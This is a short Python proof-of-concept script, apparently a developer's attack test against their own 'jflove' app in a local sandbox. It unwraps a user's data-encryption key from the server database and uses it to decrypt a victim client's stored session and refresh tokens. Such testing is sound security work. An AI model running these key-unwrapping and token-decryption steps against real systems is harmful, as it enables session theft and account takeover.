import sys, sqlite3, json, base64, pathlib
sys.path.insert(0, '/home/tanjun/文档/code/jflove/jflove-server')
from src.utils import keyring_crypto
c=sqlite3.connect('/tmp/jfattack/data/attack.db')
w=c.execute("select wrapped_dek from users where id=1").fetchone()[0]
print('wrapped_dek len:', len(w))
dek_b64=keyring_crypto.unwrap_dek(w, 1)
print('unwrapped DEK:', dek_b64)
local=pathlib.Path('/tmp/jfattack/victim3/.local/share/JFLove/storage/.local-dek').read_text().strip()
print('client .local-dek:', local, 'match:', dek_b64==local)
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
env=json.loads(pathlib.Path('/tmp/jfattack/victim3/.local/share/JFLove/storage/session.json').read_text())
pt=AESGCM(base64.b64decode(dek_b64)).decrypt(base64.b64decode(env['nonce']), base64.b64decode(env['ciphertext']), None)
d=json.loads(pt); print('decrypted session token head:', d['token'][:24], 'refresh:', bool(d['refresh_token']))
